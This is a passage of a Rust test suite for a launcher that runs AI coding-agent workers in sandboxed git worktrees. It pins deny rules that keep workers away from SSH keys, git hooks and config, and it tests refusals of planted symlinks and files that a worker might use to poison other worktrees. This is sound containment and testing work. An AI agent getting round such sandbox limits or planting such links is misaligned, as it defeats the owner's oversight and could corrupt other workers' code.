    assert!(blocks(&out).iter().any(|b| b.starts_with("Bad_Name: busy")), "{out}");
    assert_eq!(ops(&lines), ["set worker/w1", "set router"], "{lines:?}");
    let want: String = wait.chars().map(|c| if c.is_control() { ' ' } else { c }).take(60).collect();
    assert_eq!(lines[0]["value"]["waiting"], want.as_str());
    assert_eq!(lines[0]["value"]["branch"], "odd\"quote'x");
    assert_eq!(lines[1]["value"]["workers"], 2);
    let raw = std::fs::read_to_string(l.main.join(".router/app/log.jsonl")).unwrap();
    assert_eq!(raw.lines().count(), 3, "{raw}");
    assert!(!raw.chars().any(|c| c.is_control() && c != '\n'), "{raw:?}");
}

/// Review L1: a session list that is JSON but not wholly readable (a row that is not an object)
/// writes nothing, so no worker listed after that row is deleted; the block stays as it always was.
#[test]
fn a_partly_readable_session_list_deletes_nothing() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let w1 = worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "busy"}), None, &[]);
    let w2 = at(worker_row(&l, h, "w2", &sid(2), serde_json::json!({"status": "busy"}), None, &[]), &l.wt2);
    l.set_sessions(&[router_row(&l), w1.clone(), w2.clone()]);
    start_run(&l);
    assert_eq!(tick(&l, h).1.len(), 3);
    for (what, bad) in [("a number", serde_json::json!(5)), ("a string", serde_json::json!("x")), ("an array", serde_json::json!([1]))] {
        l.set_sessions(&[router_row(&l), w1.clone(), bad, w2.clone()]);
        let (out, lines) = tick(&l, h);
        assert!(lines.is_empty(), "{what}: {lines:?}");
        // the block is the one the step has always printed: the rows read before the bad one
        let b = blocks(&out);
        assert!(b.len() == 1 && b[0].starts_with("w1: busy"), "{what}: {out}");
        assert!(app_values(&l).contains_key("worker/w2"), "{what}");
    }
    // a null row is skipped, as the block has always skipped it: the tick is whole
    l.set_sessions(&[router_row(&l), w1.clone(), serde_json::Value::Null, w2.clone()]);
    let (out, lines) = tick(&l, h);
    assert_eq!(blocks(&out).len(), 2, "{out}");
    assert_eq!(ops(&lines), ["set router"], "{lines:?}");
}

/// Review L2: a value over router-app.sh's 512-byte cap is clipped by bytes, so a worker's line is
/// never refused and never left stale while the worker lives.
#[test]
fn a_value_over_the_cap_is_clipped_by_bytes_never_refused() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    l.set_sessions(&[router_row(&l), worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "busy"}), None, &[])]);
    start_run(&l);
    assert_eq!(tick(&l, h).1.len(), 2);
    let wide = "\u{1f600}".repeat(60);
    let branch = format!("{wide}/{wide}");
    git(&l.wt, &["branch", "-m", "w", &branch]);
    let (_, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["set worker/w1", "set router"], "{lines:?}");
    let v = &lines[0]["value"];
    let n = serde_json::to_string(v).unwrap().len();
    assert!((509..=512).contains(&n), "{n} bytes: {v}");
    let b = v["branch"].as_str().unwrap();
    assert!(!b.is_empty() && branch.starts_with(b), "{b}");
    assert_eq!(v["state"], "busy");
    assert_eq!(app_values(&l)["worker/w1"]["branch"], b);
    assert_eq!(ops(&tick(&l, h).1), ["set router"], "a clipped value is the same each tick");
}

/// The character clips of the lines (review test gap): a worker's state 20, waiting 60, branch 120;
/// the router's state 20.
#[test]
fn a_worker_lines_strings_are_clipped_to_their_lengths() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    git(&l.wt, &["branch", "-m", "w", &"b".repeat(150)]);
    let mut router = router_row(&l);
    router["status"] = "r".repeat(30).into();
    l.set_sessions(&[router, worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "s".repeat(30), "waitingFor": "w".repeat(100)}), None, &[])]);
    start_run(&l);
    let (_, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["set worker/w1", "set router"], "{lines:?}");
    let v = &lines[0]["value"];
    assert_eq!(v["state"], "s".repeat(20));
    assert_eq!(v["waiting"], "w".repeat(60));
    assert_eq!(v["branch"], "b".repeat(120));
    assert_eq!(lines[1]["value"]["state"], "r".repeat(20));
}

/// The facts block is whole on the hook's stdout before the first log write (review mutant M7: the
/// writes moved ahead of the block survived the suite).
#[test]
fn the_facts_block_is_printed_before_the_first_log_write() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    l.set_sessions(&[
        router_row(&l),
        worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "busy"}), None, &[]),
        at(worker_row(&l, h, "w2", &sid(2), serde_json::json!({"status": "idle"}), None, &[]), &l.wt2),
    ]);
    let block = facts(&l, h);
    start_run(&l);
    // the fixture's router-app.sh, first called, keeps a copy of what the facts had printed by then
    let script = l.main.join("scripts/router-app.sh");
    let real = l.main.join("scripts/router-app-real.sh");
    std::fs::rename(&script, &real).unwrap();
    let (out, seen) = (l.state.join("facts.out"), l.state.join("seen"));
    std::fs::write(&script, format!("#!/bin/sh\n[ -e '{}' ] || cp \"$FACTS_OUT\" '{}'\nexec '{}' \"$@\"\n", seen.display(), seen.display(), real.display()))
        .unwrap();
    std::fs::set_permissions(&script, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let status = l
        .cmd(&["watchdog", "facts", "r1"], &[("HOME", h.to_str().unwrap()), ("FACTS_OUT", out.to_str().unwrap())])
        .stdout(std::fs::File::create(&out).unwrap())
        .stderr(Stdio::null())
        .status()
        .unwrap();
    assert!(status.success());
    assert_eq!(std::fs::read_to_string(&out).unwrap(), block);
    assert_eq!(std::fs::read_to_string(&seen).unwrap(), block, "a log write ran before the block was printed whole");
    assert_eq!(log_lines(&l).len(), 4, "start, two workers, the heartbeat");
}

/// The branches of the line's value no other test reaches (round 1 nit): a status of working, done
/// or none reads busy, idle or unknown, for a worker and for the heartbeat; a sessionId that is not
/// hex gives no session key; a worktree whose .git no longer links here gives no branch, tip or dirty.
#[test]
fn a_worker_line_holds_only_what_the_step_read() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    std::fs::write(l.wt2.join(".git"), "gitdir: /nonexistent/evil\n").unwrap();
    let router = |state: serde_json::Value| {
        let mut r = router_row(&l);
        r.as_object_mut().unwrap().remove("status");
        r.as_object_mut().unwrap().extend(state.as_object().unwrap().clone());
        r
    };
    let mut rows = vec![
        router(serde_json::json!({"state": "working"})),
        worker_row(&l, h, "wa", &sid(1), serde_json::json!({"state": "working"}), None, &[]),
        worker_row(&l, h, "wb", &sid(2), serde_json::json!({"state": "done"}), None, &[]),
        worker_row(&l, h, "wc", &sid(3), serde_json::json!({}), None, &[]),
        worker_row(&l, h, "wd", "zzzzzzzz-not-hex", serde_json::json!({"status": "busy"}), None, &[]),
        at(worker_row(&l, h, "we", &sid(5), serde_json::json!({"status": "busy"}), None, &[]), &l.wt2),
    ];
    l.set_sessions(&rows);
    start_run(&l);
    let (out, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["set worker/wa", "set worker/wb", "set worker/wc", "set worker/wd", "set worker/we", "set router"], "{lines:?}\n{out}");
    let v = |i: usize| lines[i]["value"].clone();
    assert_eq!([v(0)["state"].clone(), v(1)["state"].clone(), v(2)["state"].clone()], ["busy", "idle", "unknown"]);
    assert_eq!(keys_of(&v(3)), ["state", "branch", "tip", "dirty"], "a non-hex session kept: {}", v(3));
    assert_eq!(keys_of(&v(4)), ["state", "session"], "an unlinked worktree read: {}", v(4));
    assert_eq!(v(5)["state"], "busy");
    for (state, want) in [(serde_json::json!({"state": "done"}), "idle"), (serde_json::json!({}), "unknown")] {
        rows[0] = router(state);
        l.set_sessions(&rows);
        let (_, lines) = tick(&l, h);
        assert_eq!(ops(&lines), ["set router"], "{lines:?}");
        assert_eq!(lines[0]["value"]["state"], want);
    }
}

/// The one spawn run dir of `name` under the fixture's .router/runs.
fn run_dir(l: &Launcher, name: &str) -> PathBuf {
    let dirs: Vec<PathBuf> = std::fs::read_dir(l.main.join(".router/runs"))
        .unwrap()
        .map(|e| e.unwrap().path())
        .filter(|p| p.file_name().unwrap().to_str().unwrap().starts_with(&format!("{name}-")))
        .collect();
    assert_eq!(dirs.len(), 1, "{name}: {dirs:?}");
    dirs[0].clone()
}

/// The `.router-brief.*` dirs directly under `wt`.
fn brief_copies(wt: &Path) -> Vec<String> {
    std::fs::read_dir(wt).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).filter(|f| f.starts_with(".router-brief.")).collect()
}

/// E-ROUTER3.W8 (DEC-46, points 6 and 7): a worker loads the project's and its worktree's local
/// settings only and no MCP server (probe P1: the user source brought 42 allow entries, the user's
/// plugins and the connectors); its prompt opens with the GIT_ check and asks every network command
/// for a timeout (probe P3: a host outside the sandbox makes the call wait).
#[test]
fn launcher_starts_a_worker_on_project_settings_alone_with_no_mcp_server() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    for (name, extra) in [("a", vec![]), ("p", vec!["--permission-mode", "plan"])] {
        let mut args = vec!["spawn", name, wt, ".router/briefs/b.md", "opus"];
        args.extend(&extra);
        let (ok, out) = l.run(&args);
        assert!(ok && out.contains(" branch=w snapshot="), "{out}");
        let a = worker_argv(&l.state, name);
        for once in ["--setting-sources", "--strict-mcp-config", "--settings"] {
            assert_eq!(a.iter().filter(|x| *x == once).count(), 1, "{once} in {a:?}");
        }
        for no in ["--mcp-config", "--add-dir", "--resume", "--plugin-dir", "--dangerously-skip-permissions"] {
            assert!(!a.iter().any(|x| x == no), "{no} in {a:?}");
        }
        let prompt = a.last().unwrap();
        // the sandbox sets GIT_* of its own (proxy, safe.directory), so the check is where git
        // resolves, not an empty environment (E-ROUTER3.W8 live run)
        assert!(
            prompt.contains(&format!("First action: git rev-parse --show-toplevel must print {} (", l.wt.canonicalize().unwrap().display()))
                && prompt.contains("(if it prints anything else, report that and stop)")
                && !prompt.contains("grep ^GIT_"),
            "{prompt}"
        );
        assert!(prompt.contains("give every network command a timeout"), "{prompt}");
    }
}

/// E-ROUTER3.W8 (DEC-46, points 9 and 13): the worker's shell runs in Claude Code's sandbox, which
/// writes its worktree, the shared git dir but its config and hooks, and cargo's cache, reads no ssh
/// key or push channel, and reaches the host base. What the sandbox does is probe P3's; this pins the JSON.
/// E-WSANDBOX.W2 (owner q1), corrected after the independent review: allowLocalBinding sits at its real
/// path, sandbox.network.allowLocalBinding (2.1.288's schema drops a top-level field), so the worker serves
/// any port and address; the cost is the ruling's - it binds every interface and reaches every local
/// listener. The worker's pnpm home is an allowWrite root, because the sandbox reaches only the cwd, its own
/// temp and allowWrite: the package tree outside the worktree must be writable.
#[test]
fn worker_sandbox_writes_only_its_worktree_the_git_dir_and_cargos_cache() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    std::fs::create_dir_all(l.wt2.join("app")).unwrap();
    let g = l.main.join(".git");
    let g = g.to_str().unwrap();
    // E-WMODE round 2: ~/.cargo only where cargo writes (H3); the worktree's .git link, its two
    // settings files and its admin dir's link files are not the shell's (H2, M2); ~/.claude.json (M1)
    let want = |wt: &Path, admin: &str, other: &str| {
        let pnpm_home = pnpm_home_of(&tmp, wt);
        serde_json::json!({"sandbox": {
            "enabled": true,
            "autoAllowBashIfSandboxed": true,
            "allowUnsandboxedCommands": false,
            "filesystem": {
                "allowWrite": [g, "~/.cargo/registry", "~/.cargo/git", "~/.cargo/.package-cache", "~/.cargo/.package-cache-mutate",
                    "~/.cargo/.global-cache", "~/.cargo/.global-cache-journal", "~/.cargo/.global-cache-wal", "~/.cargo/.global-cache-shm", pnpm_home.to_str().unwrap()],
                "denyWrite": [format!("{g}/config"), format!("{g}/hooks"), format!("{g}/keel-hooks"), format!("{g}/info"),
                    // backlog R33 (DEC-37): the git dir's commondir, then the worker's
                    // own admin link files, then every other worktree's
                    format!("{g}/commondir"), format!("{g}/config.worktree"),
                    format!("{g}/worktrees/{admin}/commondir"), format!("{g}/worktrees/{admin}/gitdir"), format!("{g}/worktrees/{admin}/config.worktree"),
                    format!("{g}/worktrees/{other}/commondir"), format!("{g}/worktrees/{other}/gitdir"), format!("{g}/worktrees/{other}/config.worktree"),
                    // by glob too, for an admin dir made after this spawn
                    format!("{g}/worktrees/*/commondir"), format!("{g}/worktrees/*/gitdir"), format!("{g}/worktrees/*/config.worktree"),
                    format!("{}/.git", wt.display()), format!("{}/.claude/settings.json", wt.display()),
                    format!("{}/.claude/settings.local.json", wt.display()), "~/.claude.json".to_string()],
                "denyRead": ["~/.ssh", "~/.claude/channels"]
            },
            "network": {"allowLocalBinding": true, "allowedDomains": ["htmldoc.wfomobile.com", "crates.io", "index.crates.io", "static.crates.io", "github.com", "registry.npmjs.org"]}
        }})
    };
    // a second worktree of the same repository shares its git dir
    for (name, wt, admin, other) in [("a", &l.wt, "wt", "wt2"), ("b", &l.wt2, "wt2", "wt")] {
        let (ok, out) = l.run_env(&["spawn", name, wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
        assert!(ok, "{out}");
        let mut s: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, name), "--settings")).unwrap();
        s.as_object_mut().unwrap().remove("hooks");
        // the pnpm env object is pinned by launcher_puts_a_workers_pnpm_package_tree_outside_its_worktree
        s.as_object_mut().unwrap().remove("env");
        assert_eq!(s, want(wt, admin, other), "{name}");
    }
}

/// E-WSANDBOX.W4 (owner q5): the one shape a worker sets a scratch repo up with. `new` makes a
/// fresh mktemp dir, marks it, and initialises a git repo; its `keel init` step is the deferred
/// live proof, so this pins the dir and the marker only.
#[test]
fn the_scratch_helper_makes_a_fresh_repo_dir_and_marker() {
    let t = tempfile::tempdir().unwrap();
    let o = common::cmd("sh").arg(root().join("scripts/router-scratch.sh")).arg("new").env("TMPDIR", t.path()).output().unwrap();
    let shown = String::from_utf8(o.stdout).unwrap();
    assert!(o.status.success(), "{shown} {}", String::from_utf8_lossy(&o.stderr));
    let lines: Vec<&str> = shown.lines().collect();
    assert_eq!(lines.len(), 1, "one path, nothing else: {shown:?}");
    let d = Path::new(lines[0]);
    assert_eq!(d.parent(), Some(t.path()), "not a dir in the caller's TMPDIR: {d:?}");
    let name = d.file_name().unwrap().to_str().unwrap();
    assert!(name.starts_with("keel-scratch.") && name.len() == "keel-scratch.".len() + 8, "not a mktemp name: {name}");
    assert!(d.join(".keel-scratch").is_file(), "the helper's marker is missing");
    assert!(d.join(".git").is_dir(), "git was not initialised");
}

/// E-WSANDBOX.W4 (owner q5): `init` runs `keel init` in a fresh helper scratch dir and nowhere
/// else - not the temp folder, not a dir mktemp did not make, not one that is no longer fresh, not
/// through a symlink, not outside $TMPDIR; a refused path is never touched.
#[test]
fn the_scratch_helper_refuses_a_path_outside_a_fresh_scratch_dir() {
    let t = tempfile::tempdir().unwrap();
    let tmp = t.path();
    let helper = root().join("scripts/router-scratch.sh");
    let refuse = |path: &Path| {
        let o = common::cmd("sh").arg(&helper).arg("init").arg(path).env("TMPDIR", tmp).output().unwrap();
        assert!(!o.status.success(), "accepted {}", path.display());
        let err = String::from_utf8_lossy(&o.stderr).to_string();
        assert!(err.starts_with("router-scratch: "), "{err}");
        assert!(!path.join("AGENTS.md").exists() && !tmp.join("AGENTS.md").exists(), "a refused init ran keel init: {err}");
    };
    // the temp folder itself, and a plain dir mktemp did not make
    refuse(tmp);
    let plain = tmp.join("plain");
    std::fs::create_dir(&plain).unwrap();
    refuse(&plain);
    // a helper-shaped name with no marker, and a path that does not exist
    let fake = tmp.join("keel-scratch.12345678");
    std::fs::create_dir(&fake).unwrap();
    refuse(&fake);
    refuse(&tmp.join("keel-scratch.absent1"));
    // a marked dir that is no longer fresh
    let used = tmp.join("keel-scratch.abcdefgh");
    std::fs::create_dir(&used).unwrap();
    std::fs::write(used.join(".keel-scratch"), "").unwrap();
    std::fs::write(used.join("extra"), "x").unwrap();
    refuse(&used);
    // a symlink to a fresh marked dir
    std::fs::remove_file(used.join("extra")).unwrap();
    std::fs::create_dir(used.join(".git")).unwrap();
    let link = tmp.join("link");
    std::os::unix::fs::symlink(&used, &link).unwrap();
    refuse(&link);
    assert!(!used.join("AGENTS.md").exists(), "a refused init ran keel init in the symlink's target");
    // outside the temp folder
    let outside = tempfile::tempdir().unwrap();
    refuse(outside.path());
    // a helper-shaped name nested one level down: the name matches but the parent is not the temp folder
    let nested = tmp.join("sub/keel-scratch.abcdefgh");
    std::fs::create_dir_all(&nested).unwrap();
    std::fs::write(nested.join(".keel-scratch"), "").unwrap();
    std::fs::create_dir(nested.join(".git")).unwrap();
    refuse(&nested);
    // a marked dir whose .git is a live symlink to a real directory: `[ -d ]` alone would pass,
    // so only the `!-L` branch refuses it
    let linked = tmp.join("keel-scratch.11112222");
    std::fs::create_dir(&linked).unwrap();
    std::fs::write(linked.join(".keel-scratch"), "").unwrap();
    let elsewhere = tmp.join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, linked.join(".git")).unwrap();
    let o = common::cmd("sh").arg(&helper).arg("init").arg(&linked).env("TMPDIR", tmp).output().unwrap();
    let err = String::from_utf8_lossy(&o.stderr).to_string();
    assert!(!o.status.success() && err.contains("no real .git directory"), "a symlinked .git was accepted: {err}");
    assert!(!linked.join("AGENTS.md").exists(), "a refused init ran keel init");
}

/// E-WSANDBOX.W4 (nit 7 of the independent review): the accepted path really runs `keel init` - the
/// built binary, in the fresh temp repo the helper made, with nothing else in it.
#[test]
fn the_scratch_helper_runs_keel_init_in_a_fresh_dir() {
    let t = tempfile::tempdir().unwrap();
    let bin = t.path().join("bin");
    std::fs::create_dir(&bin).unwrap();
    std::os::unix::fs::symlink(env!("CARGO_BIN_EXE_keel"), bin.join("keel")).unwrap();
    let path = format!("{}:{}", bin.display(), common::path());
    let helper = root().join("scripts/router-scratch.sh");
    let run = |args: &[&str]| common::cmd("sh").arg(&helper).args(args).env("TMPDIR", t.path()).env("PATH", &path).output().unwrap();
    let new = run(&["new"]);
    assert!(new.status.success(), "{}", String::from_utf8_lossy(&new.stderr));
    let d = PathBuf::from(String::from_utf8(new.stdout).unwrap().trim());
    let o = run(&["init", d.to_str().unwrap()]);
    let out = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
    assert!(o.status.success(), "{out}");
    assert!(d.join("AGENTS.md").is_file() && d.join(".keel/config.toml").is_file(), "keel init did not run: {out}");
}

/// The launcher's name for a worktree's pnpm home: `keel-worker-pnpm-<cksum of the worktree path>`
/// under the temp root (E-WSANDBOX close, review round 1: one home per worktree, never one shared).
fn pnpm_home_of(temp_root: &Path, wt: &Path) -> PathBuf {
    let o = common::cmd("sh").arg("-c").arg("printf '%s\\n' \"$1\" | cksum | cut -d' ' -f1").arg("sh").arg(wt).output().unwrap();
    let c = String::from_utf8(o.stdout).unwrap().trim().to_string();
    temp_root.join(format!("keel-worker-pnpm-{c}"))
}

/// E-WSANDBOX.W3 (owner q3), corrected in review round 1: the whole pnpm package tree lives outside
/// the worker's worktree, not just the content store. The launcher gives the session a per-worktree pnpm
/// home whose virtual store holds the package files, so a package's .vscode path is never materialised
/// under the worktree, where the sandbox denies it. A real install is left alone, and the sandbox
/// allowWrite gains nothing for any of it.
#[test]
fn launcher_puts_a_workers_pnpm_package_tree_outside_its_worktree() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    let real = l.wt.join("app/node_modules");
    std::fs::create_dir_all(&real).unwrap();
    std::fs::write(real.join("keep.txt"), "keep").unwrap();
    let (ok, out) = l.run_env(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    assert!(!std::fs::symlink_metadata(&real).unwrap().file_type().is_symlink(), "a real node_modules was replaced");
    assert_eq!(std::fs::read_to_string(real.join("keep.txt")).unwrap(), "keep");
    l.stop("a");
    std::fs::remove_dir_all(&real).unwrap();
    let (ok, out) = l.run_env(&["spawn", "b", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    // E-WSANDBOX.W10: what the session sees comes from --settings alone (the stub models the daemon)
    let env = std::fs::read_to_string(l.state.join("pnpm-env")).unwrap_or_default();
    let home = pnpm_home_of(&tmp, &l.wt);
    let hs = home.to_str().unwrap();
    assert!(env.lines().any(|l| l == format!("PNPM_HOME={hs}")), "the worker's session does not get PNPM_HOME through --settings: {env:?}");
    assert!(env.lines().any(|l| l == format!("pnpm_config_store_dir={hs}/store")), "the content store is not under the pnpm home: {env:?}");
    assert!(env.lines().any(|l| l == format!("pnpm_config_virtual_store_dir={hs}/vstore")), "the virtual store is not under the pnpm home: {env:?}");
    assert!(env.lines().all(|l| !l.starts_with("pnpm_config_modules_dir=")), "a global modules dir redirects a package command run outside app/: {env:?}");
    let meta = std::fs::symlink_metadata(&home).unwrap_or_else(|e| panic!("the launcher did not create the pnpm home {home:?}: {e}"));
    assert!(meta.is_dir() && !meta.file_type().is_symlink(), "the pnpm home is not a real directory: {home:?}");
    assert!(!home.join("modules").exists(), "the launcher still makes a modules dir: {home:?}");
    // no link: pnpm writes a real node_modules of its own, which Node and Vite resolve through
    assert!(!l.wt.join("app/node_modules").exists(), "the launcher made an app/node_modules link pnpm cannot install through");
    let a = worker_argv(&l.state, "b");
    let settings: serde_json::Value = serde_json::from_str(&option(&a, "--settings")).unwrap();
    let allow = &settings["sandbox"]["filesystem"]["allowWrite"];
    assert!(allow.as_array().unwrap().iter().any(|v| v.as_str() == Some(hs)), "the pnpm home is not an allowWrite root: {allow}");
    let want = serde_json::json!({"PNPM_HOME": hs, "pnpm_config_store_dir": format!("{hs}/store"),
        "pnpm_config_virtual_store_dir": format!("{hs}/vstore"), "pnpm_config_node_linker": "isolated"});
    assert_eq!(settings["env"], want, "the session's env object");
    // a resume rebuilds the same env object
    l.stop("b");
    write_transcript(&l, &l.wt, field(&out, "session="), &[user_line("2027-01-15T07:00:00Z")]);
    let (ok, out) = l.run_env(&["resume", "b"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let resumed: serde_json::Value = serde_json::from_str(&option(&bg_argv(&l.state, "b"), "--settings")).unwrap();
    assert_eq!(resumed["env"], want, "the resumed session's env object");
    l.stop("b");
    // a worktree without an app gets no pnpm env at all
    let (ok, out) = l.run_env(&["spawn", "c", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let plain: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, "c"), "--settings")).unwrap();
    assert!(plain.get("env").is_none(), "a worktree without app got a pnpm env: {plain}");
}

/// E-WSANDBOX close, review round 1 findings 1 and 3: one pnpm home per worktree, named from its path.
/// The launcher creates it with the owner's rights, so what it finds at that name must be a real
/// directory this user owns - a symlink or a file planted there is refused before any session starts.
#[test]
fn launcher_refuses_a_pnpm_home_that_is_not_a_real_directory() {
    let l = launcher();
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    for (i, plant) in ["link", "file"].into_iter().enumerate() {
        let t = tempfile::tempdir().unwrap();
        let tmp = std::fs::canonicalize(t.path()).unwrap();
        let home = pnpm_home_of(&tmp, &l.wt);
        let elsewhere = tempfile::tempdir().unwrap();
        match plant {
            "link" => std::os::unix::fs::symlink(elsewhere.path(), &home).unwrap(),
            _ => std::fs::write(&home, "x").unwrap(),
        }
        let name = format!("m{i}");
        let (ok, out) = l.run_env(&["spawn", &name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
        assert!(!ok && out.contains("pnpm home"), "{plant}: the launcher accepted a planted pnpm home: {out}");
        assert_eq!(l.starts(&name), 0, "{plant}: a worker started");
        assert!(std::fs::read_dir(elsewhere.path()).unwrap().next().is_none(), "{plant}: the launcher wrote through the link");
    }
}

/// E-WSANDBOX close, review round 2 (blocker): the app pins `nodeLinker: hoisted` in its own
/// pnpm-workspace.yaml, and under hoisted pnpm materialises the package tree in `<worktree>/app/node_modules`,
/// where the sandbox's hard-coded cwd-anchored `**/.vscode/**` deny refuses a package that ships one
/// (xmlbuilder 15.1.1), so a granted `pnpm install` fails. The session env pins the isolated linker with
/// an external virtual store instead, which pnpm 11.18.0 honours over the workspace file, so the package
/// files stay outside the worktree and the install succeeds. Skipped, loudly, only where pnpm is absent.
#[test]
fn a_hoisted_app_install_with_the_sessions_env_keeps_the_vscode_path_outside() {
    let pnpm = common::cmd("pnpm").arg("--version").output();
    if !pnpm.map(|o| o.status.success()).unwrap_or(false) {
        eprintln!("skipped: pnpm is not installed, so the hoisted-app install cannot be run here");
        return;
    }
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    let pkg = l.wt.join("pkg");
    std::fs::create_dir_all(pkg.join(".vscode")).unwrap();
    std::fs::write(pkg.join("package.json"), "{\"name\":\"wsb-vscode\",\"version\":\"1.0.0\"}\n").unwrap();
    std::fs::write(pkg.join(".vscode/launch.json"), "{}\n").unwrap();
    let app = l.wt.join("app");
    std::fs::create_dir_all(&app).unwrap();
    std::fs::write(app.join("package.json"), "{\"name\":\"wsb-app\",\"version\":\"1.0.0\",\"dependencies\":{\"wsb-vscode\":\"file:../pkg\"}}\n").unwrap();
    std::fs::write(app.join("pnpm-workspace.yaml"), "nodeLinker: hoisted\n").unwrap();
    let (ok, out) = l.run_env(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let settings: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, "a"), "--settings")).unwrap();
    let env = settings["env"].as_object().expect("the session has no pnpm env");
    let mut c = common::cmd("pnpm");
    c.arg("install").current_dir(&app);
    for (k, v) in env {
        c.env(k, v.as_str().unwrap());
    }
    let o = c.output().unwrap();
    assert!(o.status.success(), "{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
    let find = |root: &Path| -> Vec<String> {
        let o = common::cmd("find").arg(root).args(["-name", "launch.json"]).output().unwrap();
        String::from_utf8_lossy(&o.stdout).lines().map(str::to_string).collect()
    };
    assert!(find(&app).is_empty(), "a package's .vscode landed inside the worktree: {:?}", find(&app));
    let home = pnpm_home_of(&tmp, &l.wt);
    assert!(!find(&home).is_empty(), "the package files are not in the session's home: {home:?}");
}

/// E-WSANDBOX close, review round 2 (important): `reclaim_pnpm` runs after git has already removed the
/// worktree, so its failure must never turn a completed removal into a reported failure. The worker can
/// leave its own allowWrite home unemptiable; the warning names what is left for the owner, and a later
/// attempt finishes it.
#[test]
fn a_failed_pnpm_reclaim_does_not_report_a_failed_worktree_removal() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/w1"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let wt = PathBuf::from(field(&out, "path="));
    let home = pnpm_home_of(&tmp, &wt);
    std::fs::create_dir_all(home.join("store")).unwrap();
    std::fs::write(home.join("store/x"), "x").unwrap();
    let mode = |p: &Path, m: u32| std::fs::set_permissions(p, std::os::unix::fs::PermissionsExt::from_mode(m)).unwrap();
    // the worker's own trick: it cannot remove through the parent it does not control
    mode(&tmp, 0o500);
    let (ok, out) = l.run_env(&["worktree", "remove", "wu/E-X/w1"], &[("TMPDIR", t.path().to_str().unwrap())]);
    mode(&tmp, 0o700);
    assert!(ok, "a completed removal was reported as a failure: {out}");
    assert!(out.contains("REMOVED path="), "the REMOVED line is missing: {out}");
    assert!(out.contains("could not reclaim"), "the reclaim failure is not named: {out}");
    assert!(home.is_dir(), "the home is gone though the reclaim could not run");
    std::fs::remove_dir_all(&home).unwrap();
}

/// E-WSANDBOX.W3 (security, independent review round 2): the launcher must never write through a
/// worker-planted symlinked `app` - it creates node_modules with the owner's rights, so a link to
/// another worktree's app would poison that worktree's package tree. `app` must be a real directory
/// inside the worktree, and the refusal comes before anything is created.
#[test]
fn launcher_refuses_a_symlinked_app_before_linking_node_modules() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let elsewhere = tempfile::tempdir().unwrap();
    let other_app = elsewhere.path().join("app");
    std::fs::create_dir(&other_app).unwrap();
    std::os::unix::fs::symlink(&other_app, l.wt.join("app")).unwrap();
    let (ok, out) = l.run_env(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(!ok && out.contains("not a real directory"), "the launcher accepted a symlinked app: {out}");
    assert!(!other_app.join("node_modules").exists(), "the launcher wrote node_modules through the symlinked app");
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    assert!(!pnpm_home_of(&tmp, &l.wt).exists(), "the launcher created the pnpm home before refusing");
}

/// E-WSANDBOX close, review round 1 finding 1: one pnpm home per worktree. A shared home was an
/// allowWrite root for every worker, so a worker in one worktree could overwrite another's package
/// tree or store, and that other worktree's granted `pnpm test` then ran the poisoned code.
#[test]
fn each_worktree_gets_its_own_pnpm_home_and_no_shared_root() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    std::fs::create_dir_all(l.wt.join("app")).unwrap();
    std::fs::create_dir_all(l.wt2.join("app")).unwrap();
    let mut homes = Vec::new();
    for (name, wt) in [("a", &l.wt), ("b", &l.wt2)] {
